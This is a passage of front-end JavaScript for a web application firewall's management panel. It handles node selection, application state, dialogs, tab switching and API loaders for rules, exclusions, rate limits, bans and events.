    if (picker.open && !root.contains(event.relatedTarget)) picker.close();
  });
  document.addEventListener("mousedown", (event) => {
    if (picker.open && !root.contains(event.target)) picker.close();
  });

  syncTrigger();
  return picker;
};

const agentPicker = mountAgentSearchSelect($("#agent-picker"), $("#agent-select"), "选择节点");

const loadAgents = async () => {
  const [payload, plugin] = await Promise.all([
    panelJSON("/panel-api/agents"),
    panelJSON("/panel-api/plugins/waf"),
  ]);
  const agents = Array.isArray(payload.agents) ? payload.agents.filter((a) => a && a.id) : [];
  const deployed = new Set();
  const instances = Array.isArray(plugin.instances) ? plugin.instances : [];
  instances.forEach((instance) => {
    const targets = Array.isArray(instance && instance.targets) ? instance.targets : [];
    targets.forEach((target) => {
      const id = String(target || "").trim();
      if (id) deployed.add(id);
    });
  });
  const agentStatuses = Array.isArray(plugin.agent_statuses) ? plugin.agent_statuses : [];
  agentStatuses.forEach((status) => {
    if (status && status.target_scope === "active") {
      const id = String(status.agent_id || "").trim();
      if (id) deployed.add(id);
    }
  });
  const publishedEntries = Array.isArray(plugin.published_entries) ? plugin.published_entries : [];
  publishedEntries.forEach((entry) => {
    const id = String((entry && entry.agent_id) || "").trim();
    if (id) deployed.add(id);
  });
  const automaticPolicyFace = Boolean(
    plugin && plugin.package && plugin.package.runtime && plugin.package.runtime.policy,
  );
  if (automaticPolicyFace && instances.length > 0) {
    agents.forEach((agent) => deployed.add(agent.id));
  }
  agentsCache = agents.filter((agent) => deployed.has(agent.id));
  const params = new URLSearchParams(window.location.search);
  const requested = params.get("agent_id") || params.get("node_id") || "";
  selectedAgentID = agentsCache.some((agent) => agent.id === requested)
    ? requested
    : agentsCache.length === 1
      ? agentsCache[0].id
      : "";
  agentPicker.refresh(selectedAgentID);
};

// ============================================================================
// Application State
// ============================================================================

const appState = {
  view: "overview",
  rulesTab: "managed",
  insightDim: "categories",
  overview: null,
  activity: null,
  banCount: null,
  staleOverview: false,
  switchPending: false,
  writePending: false,
  settings: null,
  presets: [],
  entries: [],
  entriesPage: { page: 1, page_size: 12, total: 0 },
  entryFilter: { q: "", mode: "", page: 1 },
  managed: {
    items: [],
    categories: [],
    groupOverrides: {},
    page: 1,
    pageSize: 20,
    total: 0,
    q: "",
    category: "",
    profile: "",
    target: "",
    enabled: "",
    overridden: false,
    expandedId: "",
  },
  custom: {
    items: [],
    page: 1,
    pageSize: 15,
    total: 0,
    quota: { used: 0, limit: 1024 },
    q: "",
    action: "",
    enabled: "",
    selected: new Set(),
  },
  exclusions: {
    items: [],
    page: 1,
    pageSize: 15,
    total: 0,
    quota: { used: 0, limit: 1024 },
    q: "",
    rule_group: "",
    entry_id: "",
    selected: new Set(),
  },
  rateRules: {
    items: [],
    entry_id: "",
    adaptiveBan: {
      enabled: false,
      window_sec: 60,
      score_threshold: 25,
      violation_threshold: 5,
      slowdown_factor: 0,
      ban_durations_sec: [60, 300, 1800],
    },
    dirty: false,
  },
  bans: {
    available: true,
    items: [],
    error: "",
  },
  events: {
    items: [],
    available: true,
    total: 0,
    cursorStack: [""],
    cursorIndex: 0,
    nextCursor: "",
    mode: "",
    q: "",
    since: "",
    path: "",
    category: "",
    rule_id: "",
    source: "",
  },
  simResult: null,
  simRequest: null,
  currentEvent: null,
  editingEntry: null,
  entryMutation: null,
  editingRuleId: "",
  editingExclId: "",
  editingRateId: "",
  importKind: "rules",
  settingsDirty: false,
  statusTimer: null,
  confirmResolve: null,
};

// ============================================================================
// UI Dialog & Status Helpers
// ============================================================================

const openModal = (dialog) => {
  if (!dialog) return;
  syncWriteControls();
  if (window.NREUI && typeof window.NREUI.openDialog === "function") {
    window.NREUI.openDialog(dialog);
  } else if (typeof dialog.showModal === "function") {
    dialog._uiTrigger = document.activeElement;
    if (!dialog.open) dialog.showModal();
  }
};

const closeModal = (dialog) => {
  if (!dialog) return;
  if (window.NREUI && typeof window.NREUI.closeDialog === "function") {
    window.NREUI.closeDialog(dialog);
  } else if (typeof dialog.close === "function") {
    if (dialog.open) dialog.close();
    if (dialog._uiTrigger && dialog._uiTrigger.focus) dialog._uiTrigger.focus();
  }
};

const showStatus = (message, tone = "info") => {
  const bar = $("#app-status");
  if (!bar) return;
  if (appState.statusTimer) clearTimeout(appState.statusTimer);
  if (!message) {
    bar.hidden = true;
    bar.textContent = "";
    return;
  }
  bar.dataset.tone = tone;
  bar.textContent = message;
  bar.hidden = false;
  appState.statusTimer = setTimeout(() => {
    bar.hidden = true;
  }, 5000);
};

const setLoading = (busy, message) => {
  // An earlier refresh can finish while a switch still awaits confirmation.
  if (!busy && appState.switchPending) return;
  const el = $("#app-loading");
  const txt = $("#app-loading [data-loading-text]");
  if (el) el.hidden = !busy;
  if (txt && message) txt.textContent = message;
  const refresh = $("#refresh-state");
  if (refresh) refresh.disabled = Boolean(busy);
};

const showTopState = (state, errorCopy = null) => {
  const unavailable = $("#app-unavailable");
  const denied = $("#app-denied");
  const context = $("#app-context");
  const nodeEmpty = $("#app-node-empty");
  const execUnavail = $("#app-execution-unavailable");
  const workspace = $("#waf-workspace");
  const app = $("#waf-app");

  if (unavailable) unavailable.hidden = state !== "unavailable";
  if (denied) denied.hidden = state !== "denied";
  if (context) context.hidden = state !== "no-node" && state !== "exec-unavailable";
  if (nodeEmpty) nodeEmpty.hidden = state !== "no-node";
  if (execUnavail) execUnavail.hidden = state !== "exec-unavailable";
  if (workspace) workspace.hidden = state !== "ready";
  if (app) app.dataset.ready = state === "ready" ? "true" : "false";

  if (errorCopy && state === "unavailable") {
    const t = $("#app-unavailable-title");
    const d = $("#app-unavailable-desc");
    const b = $("#app-unavailable-retry");
    if (t) t.textContent = errorCopy.title;
    if (d) d.textContent = errorCopy.desc;
    if (b) b.textContent = errorCopy.label;
  }
  if (errorCopy && state === "denied") {
    const t = $("#app-denied-title");
    const d = $("#app-denied-desc");
    const b = $("#app-denied-retry");
    if (t) t.textContent = errorCopy.title;
    if (d) d.textContent = errorCopy.desc;
    if (b) b.textContent = errorCopy.label;
  }
};

const confirmAction = ({ title, desc, acceptLabel = "确认", danger = false, bodyHTML = "" }) =>
  new Promise((resolve) => {
    const dialog = $("#confirm-dialog");
    if (!dialog || dialog.open) return resolve(false);
    // close is queued by the browser. Settle an earlier Escape here if the
    // next prompt was opened before the earlier close event was delivered.
    appState.confirmResolve?.(false);
    $("#confirm-title").textContent = title || "确认操作";
    $("#confirm-desc").textContent = desc || "";
    const body = $("#confirm-body");
    if (body) {
      body.innerHTML = bodyHTML || "";
      body.hidden = !bodyHTML;
    }
    const accept = $("#confirm-accept");
    accept.textContent = acceptLabel;
    accept.className = danger ? "ui-btn ui-btn--danger" : "ui-btn";
    appState.confirmResolve = resolve;
    openModal(dialog);
  });

const copyText = async (text, button) => {
  try {
    if (navigator.clipboard && navigator.clipboard.writeText) {
      await navigator.clipboard.writeText(String(text || ""));
    } else {
      const ta = document.createElement("textarea");
      ta.value = String(text || "");
      ta.style.position = "fixed";
      ta.style.opacity = "0";
      document.body.append(ta);
      ta.select();
      document.execCommand("copy");
      ta.remove();
    }
    if (button) {
      const orig = button.textContent;
      button.textContent = pickL("已复制", "Copied");
      setTimeout(() => {
        button.textContent = orig;
      }, 1400);
    }
  } catch {
    if (button) button.textContent = pickL("复制失败", "Copy failed");
  }
};

// ============================================================================
// SVG Category Icons
// ============================================================================

const categoryIconSVG = (kind) => {
  const icons = {
    db: '<ellipse cx="10" cy="5.5" rx="5.5" ry="2.2"/><path d="M4.5 5.5v9c0 1.2 2.5 2.2 5.5 2.2s5.5-1 5.5-2.2v-9"/><path d="M4.5 10c0 1.2 2.5 2.2 5.5 2.2s5.5-1 5.5-2.2"/>',
    code: '<path d="m7 6.5-3.5 3.5L7 13.5M13 6.5l3.5 3.5L13 13.5M11 4.5l-2 11"/>',
    terminal: '<rect x="3" y="4.5" width="14" height="11" rx="2"/><path d="m6.5 8.5 2.2 1.8-2.2 1.8M10.5 12h3"/>',
    folder: '<path d="M3 6.5a1.5 1.5 0 0 1 1.5-1.5h3.2l1.6 1.8h6.2A1.5 1.5 0 0 1 17 8.3v6.2a1.5 1.5 0 0 1-1.5 1.5h-11A1.5 1.5 0 0 1 3 14.5v-8Z"/>',
    globe: '<circle cx="10" cy="10" r="6.5"/><path d="M3.5 10h13M10 3.5a10 10 0 0 1 0 13M10 3.5a10 10 0 0 0 0 13"/>',
    file: '<path d="M6 3.5h5.2L15 7.3V16a1 1 0 0 1-1 1H6a1 1 0 0 1-1-1V4.5a1 1 0 0 1 1-1Z"/><path d="M11 3.5v4h4"/>',
    layers: '<path d="m10 4 6.5 3.5L10 11 3.5 7.5 10 4Z"/><path d="m3.5 11.2 6.5 3.5 6.5-3.5"/>',
    lock: '<rect x="4.5" y="9" width="11" height="7" rx="1.5"/><path d="M7.2 9V6.8a2.8 2.8 0 0 1 5.6 0V9"/>',
    radar: '<circle cx="10" cy="10" r="6.5"/><circle cx="10" cy="10" r="3"/><path d="M10 10 14.5 5.5"/>',
    alert: '<path d="M10 3.5 17 16H3L10 3.5Z"/><path d="M10 8v3.6M10 13.8v.2"/>',
  };
  return `<svg viewBox="0 0 20 20" width="16" height="16" fill="none" stroke="currentColor" stroke-width="1.6" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true">${icons[kind] || icons.alert}</svg>`;
};

// ============================================================================
// View Navigation
// ============================================================================

const switchView = (nextView, { skipFetch = false } = {}) => {
  appState.view = nextView;
  $$('#waf-primary-tabs [role="tab"]').forEach((tab) => {
    const active = tab.dataset.view === nextView;
    tab.setAttribute("aria-selected", active ? "true" : "false");
    tab.setAttribute("tabindex", active ? "0" : "-1");
  });
  ["overview", "scope", "rules", "ip", "events", "simulator"].forEach((name) => {
    const panel = $(`#view-${name}`);
    if (panel) panel.hidden = name !== nextView;
  });
  renderStageNotice();
  if (!skipFetch && selectedAgentID) {
    if (nextView === "overview") loadOverview();
    else if (nextView === "scope") loadEntries();
    else if (nextView === "rules") loadActiveRulesSubtab();
    else if (nextView === "ip") openIPPanel();
    else if (nextView === "events") loadEvents();
    else if (nextView === "simulator") syncSimulatorEntryOptions();
  }
};

const switchRulesSubtab = (subtab, { skipFetch = false } = {}) => {
  appState.rulesTab = subtab;
  $$('#waf-rules-tabs [role="tab"]').forEach((tab) => {
    const active = tab.dataset.rulesTab === subtab;
    tab.setAttribute("aria-selected", active ? "true" : "false");
    tab.setAttribute("tabindex", active ? "0" : "-1");
  });
  ["managed", "custom", "exclusions", "ratelimit"].forEach((name) => {
    const panel = $(`#panel-${name}`);
    if (panel) panel.hidden = name !== subtab;
  });
  const addBtn = $("#rules-primary-add");
  if (addBtn) {
    addBtn.hidden = subtab === "managed";
    if (subtab === "exclusions") addBtn.textContent = "新建放行例外";
    else if (subtab === "ratelimit") addBtn.textContent = "新建频控规则";
    else addBtn.textContent = "新建自定义规则";
  }
  if (!skipFetch) loadActiveRulesSubtab();
};

const loadActiveRulesSubtab = () => {
  if (appState.rulesTab === "managed") return loadManagedRules();
  if (appState.rulesTab === "custom") return loadCustomRules();
  if (appState.rulesTab === "exclusions") return loadExclusions();
  if (appState.rulesTab === "ratelimit") return loadRateLimitsAndBans();
  return Promise.resolve();
};

// ============================================================================
// Data Loaders
// ============================================================================

const openIPPanel = async (options = {}) => {
  try {
    if (!window.WAFIPPanel) throw new Error(pickL("IP 策略未加载，请刷新页面", "Reload the page to load IP rules"));
    await window.WAFIPPanel.open({
      node: selectedAgentID,
      agents: agentsCache.map((a) => ({ ...a, online: isAgentOnline(a) })),
      ...options,
    });
  } catch (err) {
    if (err.name !== "AbortError") showStatus(err.message, "danger");
  }
};

const stageEnabled = (kind) => appState.overview?.[kind + "_enabled"] === true;
const stageName = (kind) => kind === "web" ? pickL("Web 防护", "Web protection") : pickL("IP 访问控制", "IP access control");
const stageForView = () => appState.view === "ip" ? "ip" : "web";
const unverifiedStage = () => pickL("防护状态未确认，请刷新", "Protection status unknown. Refresh to check.");
const renderStageNotice = () => {
  const notice = $("#stage-notice");
  if (!notice) return;
  const kind = stageForView();
  notice.hidden = appState.view === "overview" || !appState.overview || (!appState.staleOverview && stageEnabled(kind));
  if (!notice.hidden) {
    $("#stage-reenable").hidden = appState.staleOverview;
    $("#stage-notice-text").textContent = appState.staleOverview ? unverifiedStage() : pickL(
      stageName(kind) + "已关闭，不检测或记录新事件。保存的设置将在重新开启后生效。",
      stageName(kind) + " is off. No new checks or events. Saved settings apply when enabled.",
    );
  }
};

const writeControls = [
  "#stage-reenable", "#entries-all-observe", "#entries-all-deny", "[data-entry-switch]",
  "#rules-primary-add", "[data-rule-override]", "[data-group-mode]",
  "#custom-import-btn", "#add-rule", "#custom-empty-add", "#custom-select-all", "[data-custom-check]",
  "[data-custom-toggle]", "[data-custom-del]", "#custom-bulk-bar button",
  "#exclusion-import-btn", "#add-exclusion", "#exclusion-empty-add", "#exclusion-select-all",
  "[data-excl-check]", "[data-excl-toggle]", "[data-excl-del]", "#exclusion-bulk-bar button",
  "#add-rate-rule", "[data-rr-del]", "[data-unban]", "#adaptive-ban-form :is(input,select,button)",
  "#event-to-ip", "#event-exclusion-toggle", "#event-exclude-path", "#event-exclude-group", "#event-create-exclusion",
  "#save-global-settings", "#preset-grid button", "#global-settings-form :is(input,select)",
  "#ov-reset-btn", "#ov-save-btn", "#custom-submit-btn", "#exclusion-submit-btn", "#rr-submit-btn",
  ":is(#overlay-form,#custom-rule-form,#exclusion-form,#rate-rule-form) :is(input,select,textarea,button)",
  "#import-dry-run-btn", "#import-commit-btn", "#import-json-input", "[data-rule-template]",
].join(",");
let controlsLocked = false;
const syncWriteControls = () => {
  const readOnly = appState.overview?.access?.can_write === false;
  const locked = readOnly || appState.writePending || window.WAFIPPanel?.busy;
  if (!locked && !controlsLocked) return;
  controlsLocked = locked;
  $("#waf-readonly").hidden = !readOnly;
  if (locked) {
    for (const control of $$(writeControls)) {
      if (control.disabled) continue;
      control.dataset.wafLocked = "";
      control.disabled = true;
    }
  } else {
    for (const control of $$("[data-waf-locked]")) {
      delete control.dataset.wafLocked;
      control.disabled = false;
    }
  }
};

// All Web mutations change the same policy revision. Keep filters and
// navigation usable during a slow write, without committing a second edit.
const setWritePending = (pending) => {
  appState.writePending = pending;
  window.WAFIPPanel?.setWebPending(pending);
  const workspace = $(".waf-workspace");
  workspace?.setAttribute("aria-busy", String(pending));
  for (const dialog of $$(pending ? "dialog[open]" : "dialog[aria-busy]")) {
    if (pending) dialog.setAttribute("aria-busy", "true");
    else dialog.removeAttribute("aria-busy");
  }
  renderSwitches();
  syncSiteActions();
};

const renderSwitches = () => {
  const ov = appState.overview;
  agentPicker.setDisabled(appState.writePending || appState.switchPending || window.WAFIPPanel?.busy);
  window.WAFIPPanel?.setStageEnabled(appState.staleOverview ? null : ov?.ip_enabled ?? null);
  const cov = appState.activity?.coverage;
  for (const kind of ["web", "ip"]) {
    const control = $("#" + kind + "-switch");
    if (!control) continue;
    const enabled = stageEnabled(kind);
    control.setAttribute("aria-checked", String(enabled));
    control.disabled = !ov || appState.staleOverview || appState.writePending || appState.switchPending || window.WAFIPPanel?.busy || ov.access?.can_write === false;
    const off = pickL("已关闭，保留设置", "Off · Settings retained");
    const description = kind === "web"
      ? !cov
        ? appState.activity ? pickL("站点状态暂不可用", "Site status unavailable") : pickL("正在读取站点…", "Loading sites…")
        : cov.total
        ? pickL(`当前节点 · ${cov.deny || 0} 个站点拦截，${cov.observe || 0} 个观察`, `This node · ${cov.deny || 0} blocking, ${cov.observe || 0} observing`)
        : pickL("当前节点暂无 HTTP 站点", "No HTTP sites on this node")
      : pickL("HTTP、TCP、UDP 和受管入口", "HTTP, TCP, UDP and managed listeners");
    $("#" + kind + "-stage-summary").textContent = appState.staleOverview ? unverifiedStage() : enabled ? description : off;
  }
  renderStageNotice();
  syncWriteControls();
};

const toggleStage = async (kind) => {
  const ov = appState.overview;
  if (!ov || appState.staleOverview || appState.writePending || appState.switchPending || window.WAFIPPanel?.busy || ov.access?.can_write === false) return;
  const enable = !stageEnabled(kind);
  const name = stageName(kind);
  const scope = kind === "ip" ? pickL("所有节点的 HTTP、TCP、UDP 和受管入口", "HTTP, TCP, UDP and managed listeners on all nodes")
    : pickL("所有节点的 HTTP 站点", "HTTP sites on all nodes");
  const confirmed = await confirmAction({
    title: enable ? pickL("开启 " + name + "？", "Enable " + name + "?") : pickL("关闭 " + name + "？", "Turn off " + name + "?"),
    desc: enable
      ? pickL(scope + "将恢复已保存的模式和规则，拦截设置也会生效。", "Restore saved rules and blocking settings for " + scope + ".")
      : pickL(scope + "将停止此项检测和观察。保留规则和历史事件。", "Stop checks and observation for " + scope + ". Rules and past events are kept."),
    acceptLabel: enable ? pickL("开启", "Enable") : pickL("确认关闭", "Turn off"),
    danger: !enable,
  });
  if (!confirmed || ov !== appState.overview || appState.staleOverview || appState.writePending || window.WAFIPPanel?.busy) return;
  cancelRead("overview");
  appState.switchPending = true;
  showStatus("");
  setLoading(true, enable ? pickL("正在开启 " + name + "…", "Enabling " + name + "…")
    : pickL("正在关闭 " + name + "…", "Turning off " + name + "…"));
  renderSwitches();
  const result = name + (enable ? pickL("已开启", " enabled") : pickL("已关闭", " disabled"));
  try {
    const key = kind + "_enabled";
    const saved = await apiJSON("api/settings", { method: "PUT", body: { [key]: enable } });
    if (saved[key] !== enable) throw new Error(pickL("无法确认开关状态，请刷新", "Refresh to verify the switch"));
    if (ov !== appState.overview) return;
    for (const stage of ["web_enabled", "ip_enabled"]) {
      if (typeof saved[stage] === "boolean") ov[stage] = saved[stage];
    }
    if (kind === "web") loadBanCount();
    renderOverview();
    showStatus(result, "success");
  } catch (err) {
    // A gateway error can follow a committed change. Read once, never replay
    // the write, and report the observed setting without claiming who set it.
    if (ov !== appState.overview) return;
    setLoading(true, pickL("正在核对 " + name + "状态…", "Checking " + name + "…"));
    if (!await loadOverview({ reconcile: true })) return;
    if (err.denied) {
      showStatus(failureCopy(err).title, "danger");
    } else if (stageEnabled(kind) === enable) {
      showStatus(pickL("已核对，" + result, result + " (verified)"), "success");
    } else {
      const unchanged = name + (enable ? pickL("仍关闭", " is still off") : pickL("仍开启", " is still on"));
      const reason = err.isUserMessage && err.status < 500 ? err.message : pickL("请稍后刷新核对。", "Refresh again shortly.");
      showStatus(unchanged + pickL("。", ". ") + reason, "warning");
    }
  } finally {
    appState.switchPending = false;
    setLoading(false);
    setWritePending(false);
  }
};

const requests = new Map();
const cancelRead = (key) => {
  const pending = requests.get(key);
  if (!pending) return;
  requests.delete(key);
  pending.controller.abort();
};
const cancelNodeReads = () => {
  for (const key of requests.keys()) cancelRead(key);
  window.WAFIPPanel?.cancelReads();
};

const resetNodeData = () => {
  for (const dialog of $$("dialog[open]")) closeModal(dialog);
  for (const form of $$("dialog form, #sim-form")) form.reset();
  $("#sim-curl-input").value = "";
  $("#import-json-input").value = "";
  for (const id of ["event-detail", "sim-result", "preset-grid", "import-preview-box", "confirm-body"]) {
    $("#" + id)?.replaceChildren();
  }
  appState.settingsDirty = false;
  appState.editingEntry = null;
  appState.entryMutation = null;
  appState.editingRuleId = "";
  appState.editingExclId = "";
  appState.editingRateId = "";
  appState.simRequest = null;
  appState.simResult = null;
  renderSimResult();
  appState.overview = null;
  syncWriteControls();
  appState.activity = null;
  appState.banCount = null;
  appState.settings = null;
  appState.presets = [];
  appState.events.items = [];
  appState.events.nextCursor = "";
  appState.events.total = 0;
  appState.entryFilter.page = 1;
  appState.events.cursorStack = [""];
  appState.events.cursorIndex = 0;
  appState.entries = [];
  appState.currentEvent = null;
  appState.entriesPage.total = 0;
  for (const list of [appState.custom, appState.exclusions, appState.rateRules, appState.managed]) {
    list.items = [];
    list.selected?.clear();
    if ("total" in list) list.total = 0;
  }
  appState.managed.categories = [];
  appState.managed.groupOverrides = {};
  appState.managed.expandedId = "";
  appState.rateRules.dirty = false;
  for (const id of ["custom-list", "managed-list", "managed-category-grid", "exclusion-list", "rate-rules-list"]) {
    $("#" + id)?.replaceChildren();
  }
  renderEntries();
  renderEvents();
  renderRecentEvents([]);
  syncSimulatorEntryOptions();
  applyBans({ available: false });
  $("#attention-list")?.replaceChildren();
  $("#insight-bars")?.replaceChildren();
  renderSwitches();
};

const listFields = {
  entries: "entries", events: "events", bans: "bans", "managed-rules": "items",
  rules: "items", exclusions: "items", "rate-rules": "items",
};

const validRead = (key, node, data) => {
  if (data?.ready !== true || (data.agent_id && data.agent_id !== node)) return false;
  if (key === "overview") return typeof data.web_enabled === "boolean" && typeof data.ip_enabled === "boolean";
  if (key === "settings") return ["observe", "deny", "off"].includes(data.default_mode) &&
    ["balanced", "relaxed", "strict"].includes(data.profile) && Number.isInteger(data.anomaly_threshold) &&
    Number.isInteger(data.body_inspect_max_bytes) && data.body_inspect_max_bytes >= 4096 && data.body_inspect_max_bytes <= 65536 &&
    ["allow_silent", "observe_skip", "deny"].includes(data.body_truncated_action);
  if (key === "presets") return Array.isArray(data.presets);
  if (key === "preset-preview") return data.dry_run === true && !!data.preset?.id && !!data.preview?.profile &&
    !!data.preview?.default_mode && Number.isInteger(data.preview.body_inspect_max_bytes);
  if (key === "activity") return typeof data.events_available === "boolean" &&
    (!data.events_available || (data.event_summary && Array.isArray(data.recent_events)));
  if (key === "ban-count") return typeof data.bans_available === "boolean" &&
    (!data.bans_available || (Number.isSafeInteger(data.active_bans_count) && data.active_bans_count >= 0));
  return !listFields[key] || Array.isArray(data[listFields[key]]);
};

// One live read per table, shared by identical callers. Both failed and
// successful completions are scoped to the node and filter that started them.
const readLatest = (key, path, apply, onError, options = {}) => {
  const node = selectedAgentID;
  const previous = requests.get(key);
  if (!options.body && previous?.node === node && previous.path === path) return previous.promise;
  cancelRead(key);
  const controller = new AbortController();
  const read = { controller, node, path };
  requests.set(key, read);
  const current = () => requests.get(key) === read && node === selectedAgentID;
  read.promise = (async () => {
    try {
      const data = await apiJSON(path, { ...options, signal: controller.signal });
      if (!current()) return false;
      if (!validRead(key, node, data)) throw new Error(pickL("响应不完整，请重试", "Incomplete response. Try again."));
      apply(data);
      syncWriteControls();
      return true;
    } catch (err) {
      if (!current() || err.name === "AbortError") return false;
      if (err.denied || (key === "overview" && !appState.overview)) {
        cancelNodeReads();
        resetNodeData();
        const copy = failureCopy(err);
        showTopState(copy.kind, copy);
      } else if (onError) {
        onError(err);
      } else {
        if (key === "overview") {
          appState.staleOverview = true;
          renderSwitches();
        }
        showStatus(pickL("刷新失败，请重试。", "Refresh failed. Try again. ") + err.message, "danger");
      }
      return false;
    } finally {
      if (requests.get(key) === read) requests.delete(key);
    }
  })();
  return read.promise;
};

const overviewURL = (section) => `api/overview?agent_id=${encodeURIComponent(selectedAgentID)}&section=${section}`;

const loadActivity = () => {
  const update = (data) => {
    appState.activity = data;
    renderOverview();
  };
  return readLatest("activity", overviewURL("activity"), update, () => update({ events_available: false }));
};

const loadBanCount = () => {
  const update = (data) => {
    appState.banCount = data.bans_available ? data.active_bans_count : null;
    updateBansIndicator(appState.banCount);
    renderAttentionList(appState.activity?.coverage || {}, appState.banCount);
  };
  if (!stageEnabled("web")) {
    cancelRead("ban-count");
    update({ bans_available: false });
    return;
  }
  return readLatest("ban-count", overviewURL("bans"), update, () => update({ bans_available: false }));
};

const loadOverview = async ({ reconcile = false } = {}) => {
  if (!selectedAgentID || (appState.switchPending && !reconcile)) return false;
  const controls = readLatest("overview", overviewURL("controls"), (data) => {
    if (appState.staleOverview) showStatus("");
    appState.staleOverview = false;
    appState.overview = data;
    appState.settings = {
      default_mode: data.default_mode || "observe",
      profile: data.profile || "balanced",
      anomaly_threshold: Number(data.anomaly_threshold) || 0,
      effective_anomaly_threshold: Number(data.effective_anomaly_threshold) || 5,
      body_inspect_max_bytes: Number(data.body_inspect_max_bytes) || 8192,
      body_truncated_action: data.body_truncated_action || "observe_skip",
      block_response: data.block_response || null,
    };
    if (Array.isArray(data.presets) && data.presets.length) {
      appState.presets = data.presets;
    }
    if (data.adaptive_ban) {
      appState.rateRules.adaptiveBan = data.adaptive_ban;
    }
    renderOverview();
    syncSiteActions();
    if (appState.view === "overview") loadBanCount();
  });
  // Controls and recent activity have independent deadlines and failure modes.
  // A direct link to the IP editor needs neither Web traffic nor live bans.
  if (!reconcile && appState.view === "overview") loadActivity();
  return controls;
};

const loadEntries = async () => {
  if (!selectedAgentID) return;
  const f = appState.entryFilter;
  const qs = new URLSearchParams({
    agent_id: selectedAgentID,
    page: String(f.page || 1),
    page_size: String(appState.entriesPage.page_size || 12),
  });
  if (f.q) qs.set("q", f.q);
  if (f.mode) qs.set("mode", f.mode);
  return readLatest("entries", `api/entries?${qs.toString()}`, (data) => {
    appState.entries = Array.isArray(data.entries) ? data.entries : [];
    appState.entriesPage = data.entries_page || {
      page: f.page || 1,
      page_size: 12,
      total: appState.entries.length,
    };
    if (data.coverage && appState.activity) appState.activity.coverage = data.coverage;
    renderEntries();
    syncSimulatorEntryOptions();
  });
};

const loadManagedRules = async () => {
  const m = appState.managed;
  const qs = new URLSearchParams({
    page: String(m.page || 1),
    page_size: String(m.pageSize || 20),
  });
  if (m.q) qs.set("q", m.q);
  if (m.category) qs.set("category", m.category);
  if (m.profile) qs.set("profile", m.profile);
  if (m.target) qs.set("target", m.target);
  if (m.enabled) qs.set("enabled", m.enabled);
  if (m.overridden) qs.set("overridden", "true");
  return readLatest("managed-rules", `api/managed-rules?${qs.toString()}`, (data) => {
    m.items = Array.isArray(data.items) ? data.items : [];
    m.total = Number(data.total) || m.items.length;
    m.page = Number(data.page) || 1;
    m.groupOverrides = data.group_overrides || {};
    if (Array.isArray(data.categories) && data.categories.length) {
      m.categories = data.categories;
    }
    renderManagedCategoryGrid();
    renderManagedRulesTable();
  });
};

const loadCustomRules = async () => {
  const c = appState.custom;
  const qs = new URLSearchParams({
    page: String(c.page || 1),
    page_size: String(c.pageSize || 15),
  });
  if (c.q) qs.set("q", c.q);
  if (c.action) qs.set("action", c.action);
  if (c.enabled) qs.set("enabled", c.enabled);
  return readLatest("rules", `api/rules?${qs.toString()}`, (data) => {
    c.items = Array.isArray(data.items) ? data.items : [];
    c.total = Number(data.total) || 0;
    c.page = Number(data.page) || 1;
    c.quota = data.quota || { used: c.total, limit: 1024 };
    c.selected.clear();
    renderCustomRules();
  });
};

const loadExclusions = async () => {
  const e = appState.exclusions;
  const qs = new URLSearchParams({
    page: String(e.page || 1),
    page_size: String(e.pageSize || 15),
  });
  if (e.q) qs.set("q", e.q);
  if (e.rule_group) qs.set("rule_group", e.rule_group);
  if (e.entry_id) qs.set("entry_id", e.entry_id);
  return readLatest("exclusions", `api/exclusions?${qs.toString()}`, (data) => {
    e.items = Array.isArray(data.items) ? data.items : [];
    e.total = Number(data.total) || 0;
    e.page = Number(data.page) || 1;
    e.quota = data.quota || { used: e.total, limit: 1024 };
    e.selected.clear();
    renderExclusions();
  });
};

const applyBans = (data) => {
  appState.bans = {
    available: data.available !== false,
    items: Array.isArray(data.bans) ? data.bans : [],
    error: data.error || "",
  };
  cancelRead("ban-count");
  appState.banCount = appState.bans.available ? appState.bans.items.length : null;
  updateBansIndicator(appState.banCount);
  renderBans();
};

const loadBansOnly = async () => {
  if (!selectedAgentID) return;
  return readLatest("bans", `api/bans?agent_id=${encodeURIComponent(selectedAgentID)}`, applyBans,
    (err) => applyBans({ available: false, bans: [], error: err.message }));
};

const loadRateLimitsAndBans = async () => {
  const qs = new URLSearchParams();
  if (appState.rateRules.entry_id) qs.set("entry_id", appState.rateRules.entry_id);
  // Rate rules already carry the adaptive ban settings. A slow node's live
  // ban list must not hold up local rule editing.
  const rules = readLatest("rate-rules", `api/rate-rules${qs.size ? "?" + qs : ""}`, (data) => {
    appState.rateRules.items = Array.isArray(data.items) ? data.items : [];
    if (data.adaptive_ban) appState.rateRules.adaptiveBan = data.adaptive_ban;
    renderRateRules();
    renderAdaptiveBanForm();
  });
  await Promise.all([rules, loadBansOnly()]);
};

const eventSinceTimestamp = (windowKey) => {
  const durations = { "1h": 3600e3, "24h": 86400e3, "7d": 7 * 86400e3 };
  const ms = durations[windowKey];
  return ms ? new Date(Date.now() - ms).toISOString() : "";
};

const loadEvents = async () => {
  if (!selectedAgentID) return;
  const ev = appState.events;
  const qs = new URLSearchParams({
    agent_id: selectedAgentID,
    limit: "20",
  });
  if (ev.mode) qs.set("mode", ev.mode);
  if (ev.q) qs.set("q", ev.q);
  if (ev.path) qs.set("path", ev.path);
  if (ev.category) qs.set("category", ev.category);
  if (ev.rule_id) qs.set("rule_id", ev.rule_id);
  if (ev.source) qs.set("source", ev.source);
  const since = eventSinceTimestamp(ev.since);
  if (since) qs.set("since", since);
  const cursor = ev.cursorStack[ev.cursorIndex] || "";
  if (cursor) qs.set("cursor", cursor);

  return readLatest("events", `api/events?${qs.toString()}`, (data) => {
    ev.available = data.events_available !== false;
    ev.items = Array.isArray(data.events) ? data.events : [];
    ev.nextCursor = data.next_cursor || "";
    ev.total = Number(data.total) || ev.items.length;
    renderEvents();
  });
};

const updateBansIndicator = (count) => {
  const n = Number(count) || 0;
  const link = $("#events-bans-link");
  const badge = $("#events-bans-badge");
  if (badge) badge.textContent = String(n);
  if (link) link.hidden = n <= 0;
  const bansCount = $("#bans-count");
  if (bansCount) bansCount.textContent = String(n);
};

const renderOverview = () => {
  const ov = appState.overview;
  if (!ov) return;

  const activity = appState.activity;
  const summary = activity?.events_available && activity.event_summary;
  renderSwitches();
  for (const key of ["deny", "observe", "skip"]) {
    const stat = $("#stat-" + key);
    if (stat) stat.textContent = summary ? String(summary[key] || 0) : "—";
  }
  const notice = $("#workspace-notice");
  if (notice) {
    notice.textContent = activity?.notice || "";
    notice.hidden = !activity?.notice;
  }
  $("#view-overview").dataset.activity = activity ? "ready" : "loading";
